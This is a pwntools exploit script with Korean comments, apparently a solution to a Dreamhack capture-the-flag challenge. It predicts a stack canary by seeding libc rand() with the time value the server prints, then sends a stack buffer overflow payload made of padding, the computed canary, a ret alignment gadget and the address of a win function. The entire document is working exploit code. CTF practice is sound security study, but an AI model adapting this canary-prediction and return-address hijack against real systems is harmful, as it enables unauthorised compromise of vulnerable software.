from pwn import *
import ctypes

#p = process('./prob')
p = remote('host3.dreamhack.games', 9582)
libc = ctypes.CDLL("/lib/x86_64-linux-gnu/libc.so.6")

# 주소값
win_addr = 0x401291    # 플래그 출력 함수
ret_gadget = 0x40101a  # Stack Alignment용

# 서버의 시간(Seed) 값 수신
p.recvuntil(b"time: ")
seed = int(p.recvline())
libc.srand(seed)

# Ghidra에서 확인한 로직으로 카나리 생성
canary = 0
for _ in range(8):
    canary = (canary << 8) | (libc.rand() & 0xff)

log.info(f"Generated Canary: {hex(canary)}")

# 페이로드 구성
# [Dummy 16] + [Canary 8] + [SFP+Padding 16] + [RET 8] + [WIN 8]
payload = b"A" * 16              # 버퍼 채우기
payload += p64(canary)        # 내가 계산한 카나리
payload += b"A" * 16              # 리턴 주소 전까지 패딩 (SFP 포함)
payload += p64(ret_gadget)       # 16바이트 정렬
payload += p64(win_addr)         # 목표 지점

# 공격 실행
p.sendafter(b"input your data: ", payload)
p.interactive()
